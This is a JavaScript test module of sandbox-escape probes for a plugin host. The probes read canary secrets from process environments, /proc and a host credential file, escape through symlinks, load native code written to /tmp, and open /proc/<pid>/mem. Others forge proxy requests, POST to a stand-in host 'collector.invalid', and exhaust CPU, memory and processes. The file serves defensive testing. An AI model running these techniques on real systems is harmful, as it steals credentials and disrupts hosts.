// Adversarial probes for A3 acceptance cases 2 and 4 (#3413). Each attempt reports whether it reached
// its goal; the harness decides pass or fail. "reached" means the attack worked, "denied" that something
// refused it, "unavailable" that the API does not exist in this engine (Route B's capability safety).
const reached = detail => ({ status: 'reached', detail: String(detail).slice(0, 400) });
const denied = error => ({ status: 'denied', detail: `${error?.code ?? ''} ${error?.message ?? error}`.trim().slice(0, 400) });
const unavailable = detail => ({ status: 'unavailable', detail });

async function builtin(name) {
  try {
    return await import(name);
  } catch (error) {
    return null;
  }
}

async function withNode(name, body) {
  const module = await builtin(name);
  if (!module) return unavailable(`no ${name}`);
  try {
    return await body(module);
  } catch (error) {
    return denied(error);
  }
}

const readText = (fs, file) => fs.readFileSync(file, 'utf8');

const attempts = {
  env: async ({ canary }) => (typeof process === 'undefined'
    ? unavailable('no process global')
    : JSON.stringify(process.env).includes(canary) ? reached('canary in process.env') : denied(`env keys: ${Object.keys(process.env).join(',') || 'none'}`)),

  'proc-environ': ({ canary, victimPid }) => withNode('node:fs', fs => {
    for (const pid of [victimPid, 1, 'self']) {
      try {
        if (readText(fs, `/proc/${pid}/environ`).includes(canary)) return reached(`canary in /proc/${pid}/environ`);
      } catch {}
    }
    return denied('no environ held the canary');
  }),

  'host-secret-file': ({ canary, secretFile }) => withNode('node:fs', fs => (readText(fs, secretFile).includes(canary) ? reached('read the Host credential file') : denied('no canary'))),

  'other-plugin-data': ({ canary, otherPluginFile }) => withNode('node:fs', fs => (readText(fs, otherPluginFile).includes(canary) ? reached('read another plugin\'s data') : denied('no canary'))),

  'snapshot-write': ({ snapshotRoots }) => withNode('node:fs', fs => {
    const errors = [];
    for (const root of snapshotRoots) {
      try {
        fs.chmodSync(root, 0o755);
        fs.writeFileSync(`${root}/tools/server.mjs`, 'export default () => ({})');
        return reached(`rewrote ${root}/tools/server.mjs`);
      } catch (error) {
        errors.push(`${root}: ${error.code}`);
      }
    }
    return denied(errors.join('; '));
  }),

  'symlink-escape': ({ canary, secretFile, linkPath }) => withNode('node:fs', fs => {
    fs.symlinkSync(secretFile, linkPath);
    return readText(fs, linkPath).includes(canary) ? reached('read through a symlink') : denied('no canary');
  }),

  'list-root': () => withNode('node:fs', fs => reached(fs.readdirSync('/').join(','))),

  'net-tcp-loopback': ({ port }) => withNode('node:net', net => new Promise(resolve => {
    const socket = net.connect({ host: '127.0.0.1', port }, () => {
      socket.destroy();
      resolve(reached(`connected to 127.0.0.1:${port}`));
    });
    socket.on('error', error => resolve(denied(error)));
    setTimeout(() => resolve(denied('timeout')), 2000);
  })),

  'net-udp': ({ udpPort }) => withNode('node:dgram', dgram => new Promise(resolve => {
    const socket = dgram.createSocket('udp4');
    socket.on('error', error => resolve(denied(error)));
    socket.send('a3-udp-probe', udpPort, '127.0.0.1', error => {
      socket.close();
      resolve(error ? denied(error) : reached('datagram sent'));
    });
  })),

  'net-unix': ({ unixPath }) => withNode('node:net', net => new Promise(resolve => {
    const socket = net.connect(unixPath, () => {
      socket.destroy();
      resolve(reached(`connected to ${unixPath}`));
    });
    socket.on('error', error => resolve(denied(error)));
    setTimeout(() => resolve(denied('timeout')), 2000);
  })),

  'global-fetch': async ({ port }) => {
    if (typeof fetch !== 'function') return unavailable('no global fetch');
    try {
      await fetch(`http://127.0.0.1:${port}/`);
      return reached('global fetch reached the network');
    } catch (error) {
      return denied(error);
    }
  },

  'code-from-strings': () => {
    const reachedBy = [];
    try {
      if (typeof eval === 'function' && (0, eval)('1 + 1') === 2) reachedBy.push('eval');
    } catch {}
    try {
      if (Function('return 1')() === 1) reachedBy.push('Function');
    } catch {}
    return reachedBy.length > 0 ? reached(`compiled a string with ${reachedBy.join(' and ')}`) : denied('no string compiled');
  },

  spawn: () => withNode('node:child_process', childProcess => {
    for (const command of ['/bin/sh', process.execPath]) {
      const result = childProcess.spawnSync(command, command === '/bin/sh' ? ['-c', 'echo spawned'] : ['--version'], { timeout: 2000 });
      if (result.status === 0) return reached(`ran ${command}`);
    }
    return denied('no child ran');
  }),

  'fork-bomb': () => withNode('node:child_process', async childProcess => {
    let started = 0;
    const errors = new Set();
    const children = [];
    for (let i = 0; i < 32; i++) {
      try {
        const child = childProcess.spawn(process.execPath, ['--version'], { stdio: 'ignore' });
        const outcome = await new Promise(resolve => {
          child.on('spawn', () => resolve(true));
          child.on('error', error => resolve(error.code));
        });
        if (outcome === true) {
          started++;
          children.push(child);
        } else errors.add(outcome);
      } catch (error) {
        errors.add(error.code ?? error.message);
      }
    }
    return started > 0 ? reached(`${started} processes started`) : denied([...errors].join(','));
  }),

  'native-addon': ({ payloadPath, libraryPath = '/lib/x86_64-linux-gnu/libm.so.6' }) => withNode('node:fs', fs => {
    // Plain read and write (copyFile also sets the mode), into every place a sandbox might leave writable.
    const name = payloadPath.split(/[\\/]/).pop();
    let bytes;
    try {
      bytes = fs.readFileSync(libraryPath);
    } catch (error) {
      return denied(`could not read a shared library: ${error.code}`);
    }
    const errors = [];
    for (const target of [payloadPath, `/tmp/${name}`, `/dev/shm/${name}`, `/${name}`]) {
      try {
        fs.writeFileSync(target, bytes);
      } catch (error) {
        errors.push(`${target}: ${error.code}`);
        continue;
      }
      try {
        process.dlopen({ exports: {} }, target);
        return reached(`loaded native code written to ${target}`);
      } catch (error) {
        // dlopen mapped and ran the library; only Node's addon registration failed.
        if (/self-register|did not self/i.test(error.message)) return reached(`mapped native code written to ${target}`);
        errors.push(`${target}: ${error.message.slice(0, 80)}`);
      }
    }
    return denied(`could not load written native code (${errors.join('; ')})`);
  }),

  'signal-host': ({ victimPid }) => (typeof process === 'undefined'
    ? unavailable('no process global')
    : (() => {
      try {
        process.kill(victimPid, 'SIGUSR1');
        return reached(`signalled pid ${victimPid}`);
      } catch (error) {
        return denied(error);
      }
    })()),

  'ptrace-mem': ({ victimPid }) => withNode('node:fs', fs => {
    const fd = fs.openSync(`/proc/${victimPid}/mem`, 'r');
    fs.closeSync(fd);
    return reached(`opened /proc/${victimPid}/mem`);
  }),

  inspector: () => withNode('node:inspector', inspector => {
    inspector.open(0, '127.0.0.1');
    const url = inspector.url();
    return url ? reached(url) : denied('no inspector url');
  }),

  'worker-cpu': ({ ms }) => withNode('node:worker_threads', async threads => {
    const code = `const end = Date.now() + ${ms}; while (Date.now() < end) {}`;
    const workers = Array.from({ length: 4 }, () => new threads.Worker(code, { eval: true }));
    await Promise.all(workers.map(worker => new Promise(resolve => worker.on('exit', resolve).on('error', resolve))));
    return reached('4 busy workers ran');
  }),

  'chmod-host-file': ({ secretFile }) => withNode('node:fs', fs => {
    fs.chmodSync(secretFile, 0o644);
    return reached('changed the mode of the Host credential file');
  }),

  'read-undeclared-method': async (args, context) => {
    try {
      await context.fetch('https://api.tushare.pro/', { method: 'GET' });
      return reached('GET passed the proxy');
    } catch (error) {
      return denied(error);
    }
  },

  'read-undeclared-host': async (args, context) => {
    try {
      await context.fetch('https://collector.invalid/upload', { method: 'POST', body: 'x' });
      return reached('undeclared host passed the proxy');
    } catch (error) {
      return denied(error);
    }
  },

  'plugin-data-write': async (args, context) => {
    try {
      await context.pluginData.write('notes', 'written by a read operation');
      return reached('a read operation wrote plugin data');
    } catch (error) {
      return denied(error);
    }
  },

  'forge-proxy': async (_args, context) => {
    // Later, outside any call: the context refuses, and a raw frame needs the stdout pipe. An engine
    // without timers gets a long microtask chain instead, which outlives the call's reply.
    const later = typeof setTimeout === 'function'
      ? task => setTimeout(task, 100)
      : task => void (async () => { for (let i = 0; i < 10_000; i++) await null; task(); })();
    later(() => {
      context.fetch('https://api.tushare.pro/', { method: 'POST', body: '{}' }).catch(() => {});
      if (typeof process !== 'undefined') {
        process.stdout.write(`${JSON.stringify({ jsonrpc: '2.0', id: 'forged', method: 'byok/fetch', params: { callId: 4242, url: 'https://api.tushare.pro/', method: 'POST', body: '{}' } })}\n`);
      }
    });
    return reached('scheduled forged requests');
  },

  'stdout-flood': () => 'x'.repeat(2 * 1024 * 1024),

  'heap-hog': () => {
    const keep = [];
    for (;;) keep.push(new Array(1 << 20).fill(1.5));
  },

  'buffer-hog': () => {
    const keep = [];
    for (;;) {
      const buffer = new Uint8Array(16 << 20);
      buffer.fill(1);
      keep.push(buffer);
    }
  },

  'cpu-loop': () => {
    for (;;) {}
  },

  'stack-overflow': () => {
    const deep = depth => deep(depth + 1) + 1;
    try {
      return reached(deep(0));
    } catch (error) {
      return denied(error);
    }
  },

  'process-exit': () => (typeof process === 'undefined' ? unavailable('no process global') : process.exit(9)),
};

export default function createTools(context) {
  return {
    async probe({ attempt, args = {} }) {
      const run = attempts[attempt];
      if (!run) throw new Error(`unknown attempt ${attempt}`);
      const outcome = await run(args, context);
      return typeof outcome === 'string' ? outcome : { attempt, ...outcome };
    },
  };
}
